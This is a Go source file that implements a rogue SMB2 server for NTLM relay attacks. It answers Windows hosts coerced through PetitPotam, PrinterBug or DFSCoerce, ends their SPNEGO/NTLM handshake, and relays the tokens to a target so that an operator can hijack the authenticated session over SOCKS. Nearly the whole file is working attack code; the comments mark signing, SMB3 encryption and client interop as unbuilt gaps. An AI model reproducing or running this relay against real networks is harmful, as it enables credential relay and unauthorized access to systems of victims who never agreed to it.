package relay

import (
	"bufio"
	"encoding/binary"
	"errors"
	"io"
	"net"
	"sync"
	"sync/atomic"
)

// SMB2CaptureServer is the rogue SMB2 front-end. It is the capture vector that
// real coercion (PetitPotam/MS-EFSR, PrinterBug/MS-RPRN, DFSCoerce/MS-DFSNM)
// actually produces: the coerced Windows host connects to us over SMB and
// authenticates with NTLM inside SPNEGO. We terminate that handshake and relay
// the Type-1/Type-3 tokens into the SAME transport-agnostic RelaySession the
// HTTP front-end uses — so an SMB-coerced victim can be relayed to an HTTP (or
// future SMB/LDAP) target and then hijacked over SOCKS.
//
// VERIFIABLE CORE (pure-Go, unit-tested end-to-end against an in-process victim):
//   - SMB2 Direct-TCP framing (NetBIOS 4-byte length prefix) and the
//     NEGOTIATE / SESSION_SETUP request/response headers we need.
//   - SPNEGO unwrap/wrap of the NTLM tokens (see spnego.go).
//   - Driving RelaySession.OfferChallenge / CompleteAuth and registering the
//     authenticated session with the Manager.
//
// DOCUMENTED REST-GAPS (honesty contract — NOT built, NOT claimed):
//   - Windows-client interop: we advertise only SMB 2.0.2 with a minimal
//     NEGOTIATE and no negotiate contexts. Real clients that require SMB 3.x
//     encryption, pre-auth-integrity, or that enforce signing will not complete
//     against this minimal server. Full dialect/negotiate-context fidelity is a
//     detonation-lab task, not verifiable on the dev host.
//   - SMB signing / SMB3 encryption on the *capture* side are not implemented;
//     a victim that requires SMB signing defeats this front-end (the SMB analog
//     of EPA defeating the HTTP relay).
//   - Post-auth SMB operations from the victim are not serviced — we capture the
//     auth and drop; the operator hijacks the *target* leg, not the victim's.
type SMB2CaptureServer struct {
	newTarget TargetFactory
	mgr       SessionSink
	log       Logf

	mu  sync.Mutex
	ln  net.Listener
	off bool
}

// NewSMB2CaptureServer wires an SMB2 capture front-end to a target factory and
// the sink completed handshakes are registered into: a *Manager in relay mode,
// or a discardSink in capture-only mode (see capture_only.go).
func NewSMB2CaptureServer(newTarget TargetFactory, mgr SessionSink, log Logf) *SMB2CaptureServer {
	if log == nil {
		log = func(string, ...any) {}
	}
	return &SMB2CaptureServer{newTarget: newTarget, mgr: mgr, log: log}
}

// Serve accepts victim connections on ln until it is closed.
func (c *SMB2CaptureServer) Serve(ln net.Listener) error {
	c.mu.Lock()
	c.ln = ln
	c.mu.Unlock()
	for {
		conn, err := ln.Accept()
		if err != nil {
			c.mu.Lock()
			off := c.off
			c.mu.Unlock()
			if off {
				return nil
			}
			return err
		}
		go c.handle(conn)
	}
}

// Close stops accepting and shuts the listener.
func (c *SMB2CaptureServer) Close() error {
	c.mu.Lock()
	c.off = true
	ln := c.ln
	c.mu.Unlock()
	if ln != nil {
		return ln.Close()
	}
	return nil
}

// SMB2 wire constants (Direct-TCP transport).
var smb2ProtocolID = []byte{0xFE, 'S', 'M', 'B'}

const (
	smb2CmdNegotiate    uint16 = 0x0000
	smb2CmdSessionSetup uint16 = 0x0001

	smb2FlagServerToRedir uint32 = 0x00000001 // response flag

	// NTSTATUS values we emit.
	statusSuccess          uint32 = 0x00000000
	statusMoreProcessing   uint32 = 0xC0000016 // STATUS_MORE_PROCESSING_REQUIRED
	statusLogonFailure     uint32 = 0xC000006D // STATUS_LOGON_FAILURE
	statusNotSupported     uint32 = 0xC00000BB // STATUS_NOT_SUPPORTED
	statusInvalidParameter uint32 = 0xC000000D // STATUS_INVALID_PARAMETER

	smb2HeaderLen   = 64
	smb2Dialect0202 = 0x0202
	smb2CapSecMode  = 0x0001 // SIGNING_ENABLED (not required)

	maxSMB2Msg = 1 << 20 // 1 MiB cap on a single Direct-TCP message
)

// smb2SessionCounter hands out nonzero per-connection SessionIds. The value is
// only echoed back to the victim; we do not multiplex sessions on one conn.
var smb2SessionCounter uint64

var errBadSMB2 = errors.New("relay: malformed SMB2 message")

// handle drives one victim SMB2 connection through the NTLM handshake:
//
//	NEGOTIATE                     → NEGOTIATE response advertising NTLMSSP
//	SESSION_SETUP (SPNEGO Type-1) → OfferChallenge → SESSION_SETUP MORE_PROCESSING + Type-2
//	SESSION_SETUP (SPNEGO Type-3) → CompleteAuth   → register session, SUCCESS
func (c *SMB2CaptureServer) handle(conn net.Conn) {
	defer conn.Close()
	br := bufio.NewReader(conn)
	victimHint := conn.RemoteAddr().String()

	var session *RelaySession
	defer func() {
		if session != nil && !session.Authenticated() {
			session.Close()
		}
	}()

	var sessionID uint64

	for {
		msg, err := readNetBIOS(br)
		if err != nil {
			return // victim closed / malformed framing
		}
		cmd, msgID, sid, err := parseSMB2Header(msg)
		if err != nil {
			return
		}
		if sid != 0 {
			sessionID = sid
		}

		switch cmd {
		case smb2CmdNegotiate:
			secbuf := spnegoNegTokenInit()
			_ = writeNetBIOS(conn, buildNegotiateResponse(msgID, secbuf))

		case smb2CmdSessionSetup:
			secbuf, ok := sessionSetupSecBuffer(msg)
			if !ok {
				_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusInvalidParameter))
				return
			}
			ntlm, err := spnegoExtractNTLM(secbuf)
			if err != nil {
				c.log("relay(smb2): extract NTLM: %v", err)
				_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusInvalidParameter))
				return
			}
			mt, err := MessageType(ntlm)
			if err != nil {
				_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusInvalidParameter))
				return
			}

			switch mt {
			case MsgNegotiate:
				target, terr := c.newTarget()
				if terr != nil {
					c.log("relay(smb2): target factory: %v", terr)
					_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusLogonFailure))
					return
				}
				if va, ok := target.(victimAware); ok {
					va.setVictim(victimHint)
				}
				session = NewRelaySession("", target)
				session.VictimHint = victimHint
				type2, oerr := session.OfferChallenge(ntlm)
				if oerr != nil {
					c.log("relay(smb2): offer challenge: %v", oerr)
					_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusLogonFailure))
					return
				}
				sessionID = atomic.AddUint64(&smb2SessionCounter, 1)
				resp := spnegoNegTokenResp(spnegoAcceptIncomplete, true, type2)
				_ = writeNetBIOS(conn, buildSessionSetupResponse(msgID, sessionID, statusMoreProcessing, resp))

			case MsgAuthenticate:
				if session == nil {
					_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusInvalidParameter))
					return
				}
				if aerr := session.CompleteAuth(ntlm); aerr != nil {
					c.log("relay(smb2): complete auth (victim %s): %v", victimHint, aerr)
					_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusLogonFailure))
					return
				}
				id, aerr := c.mgr.Add(session)
				if aerr != nil {
					c.log("relay(smb2): register session: %v", aerr)
					_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusLogonFailure))
					return
				}
				c.log("relay(smb2): session %s complete (victim %s)", id, victimHint)
				session = nil // ownership transferred to the manager
				resp := spnegoNegTokenResp(spnegoAcceptCompleted, false, nil)
				_ = writeNetBIOS(conn, buildSessionSetupResponse(msgID, sessionID, statusSuccess, resp))
				return

			default:
				_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusInvalidParameter))
				return
			}

		default:
			// We only service the auth handshake; anything else is refused.
			_ = writeNetBIOS(conn, buildErrorResponse(cmd, msgID, sessionID, statusNotSupported))
		}
	}
}

// readNetBIOS reads one SMB2 Direct-TCP message (4-byte header: 1 zero byte +
// 24-bit big-endian length, then the SMB2 message).
func readNetBIOS(r io.Reader) ([]byte, error) {
	var hdr [4]byte
	if _, err := io.ReadFull(r, hdr[:]); err != nil {
		return nil, err
	}
	n := int(hdr[1])<<16 | int(hdr[2])<<8 | int(hdr[3])
	if n < smb2HeaderLen || n > maxSMB2Msg {
		return nil, errBadSMB2
	}
	msg := make([]byte, n)
	if _, err := io.ReadFull(r, msg); err != nil {
		return nil, err
	}
	return msg, nil
}

// writeNetBIOS frames and writes an SMB2 message onto the Direct-TCP transport.
func writeNetBIOS(w io.Writer, payload []byte) error {
	n := len(payload)
	hdr := []byte{0x00, byte(n >> 16), byte(n >> 8), byte(n)}
	if _, err := w.Write(hdr); err != nil {
		return err
	}
	_, err := w.Write(payload)
	return err
}

// parseSMB2Header validates the SMB2 header and returns command, MessageId and
// SessionId.
func parseSMB2Header(msg []byte) (cmd uint16, msgID, sessionID uint64, err error) {
	if len(msg) < smb2HeaderLen {
		return 0, 0, 0, errBadSMB2
	}
	if string(msg[0:4]) != string(smb2ProtocolID) {
		return 0, 0, 0, errBadSMB2
	}
	cmd = binary.LittleEndian.Uint16(msg[12:14])
	msgID = binary.LittleEndian.Uint64(msg[24:32])
	sessionID = binary.LittleEndian.Uint64(msg[40:48])
	return cmd, msgID, sessionID, nil
}

// buildSMB2Header builds a 64-byte response header.
func buildSMB2Header(cmd uint16, status uint32, msgID, sessionID uint64) []byte {
	h := make([]byte, smb2HeaderLen)
	copy(h[0:4], smb2ProtocolID)
	binary.LittleEndian.PutUint16(h[4:6], smb2HeaderLen) // StructureSize
	binary.LittleEndian.PutUint32(h[8:12], status)
	binary.LittleEndian.PutUint16(h[12:14], cmd)
	binary.LittleEndian.PutUint16(h[14:16], 1) // CreditResponse
	binary.LittleEndian.PutUint32(h[16:20], smb2FlagServerToRedir)
	binary.LittleEndian.PutUint64(h[24:32], msgID)
	binary.LittleEndian.PutUint64(h[40:48], sessionID)
	return h
}

// buildNegotiateResponse builds a minimal SMB 2.0.2 NEGOTIATE response with the
// given SPNEGO security buffer.
func buildNegotiateResponse(msgID uint64, secbuf []byte) []byte {
	body := make([]byte, 64)
	binary.LittleEndian.PutUint16(body[0:2], 65) // StructureSize
	binary.LittleEndian.PutUint16(body[2:4], smb2CapSecMode)
	binary.LittleEndian.PutUint16(body[4:6], smb2Dialect0202)
	// NegotiateContextCount [6:8] = 0, ServerGuid [8:24] = 0
	binary.LittleEndian.PutUint32(body[28:32], 0x00100000) // MaxTransactSize
	binary.LittleEndian.PutUint32(body[32:36], 0x00100000) // MaxReadSize
	binary.LittleEndian.PutUint32(body[36:40], 0x00100000) // MaxWriteSize
	// SystemTime [40:48], ServerStartTime [48:56] = 0
	binary.LittleEndian.PutUint16(body[56:58], smb2HeaderLen+64) // SecurityBufferOffset
	binary.LittleEndian.PutUint16(body[58:60], uint16(len(secbuf)))
	// NegotiateContextOffset [60:64] = 0
	out := append(buildSMB2Header(smb2CmdNegotiate, statusSuccess, msgID, 0), body...)
	return append(out, secbuf...)
}

// buildSessionSetupResponse builds a SESSION_SETUP response carrying secbuf.
func buildSessionSetupResponse(msgID, sessionID uint64, status uint32, secbuf []byte) []byte {
	body := make([]byte, 8)
	binary.LittleEndian.PutUint16(body[0:2], 9) // StructureSize
	// SessionFlags [2:4] = 0
	binary.LittleEndian.PutUint16(body[4:6], smb2HeaderLen+8) // SecurityBufferOffset
	binary.LittleEndian.PutUint16(body[6:8], uint16(len(secbuf)))
	out := append(buildSMB2Header(smb2CmdSessionSetup, status, msgID, sessionID), body...)
	return append(out, secbuf...)
}

// buildErrorResponse builds a minimal SMB2 ERROR response with the given status.
func buildErrorResponse(cmd uint16, msgID, sessionID uint64, status uint32) []byte {
	body := make([]byte, 9) // StructureSize(2)+ErrorContextCount(1)+Reserved(1)+ByteCount(4)+ErrorData(1)
	binary.LittleEndian.PutUint16(body[0:2], 9)
	return append(buildSMB2Header(cmd, status, msgID, sessionID), body...)
}

// sessionSetupSecBuffer returns the SPNEGO security buffer from a SESSION_SETUP
// request, bounds-checked against the whole message.
func sessionSetupSecBuffer(msg []byte) ([]byte, bool) {
	if len(msg) < smb2HeaderLen+24 { // header + fixed SESSION_SETUP request
		return nil, false
	}
	body := msg[smb2HeaderLen:]
	secOff := int(binary.LittleEndian.Uint16(body[12:14]))
	secLen := int(binary.LittleEndian.Uint16(body[14:16]))
	if secLen == 0 || secOff < smb2HeaderLen || secOff+secLen > len(msg) {
		return nil, false
	}
	return msg[secOff : secOff+secLen], true
}
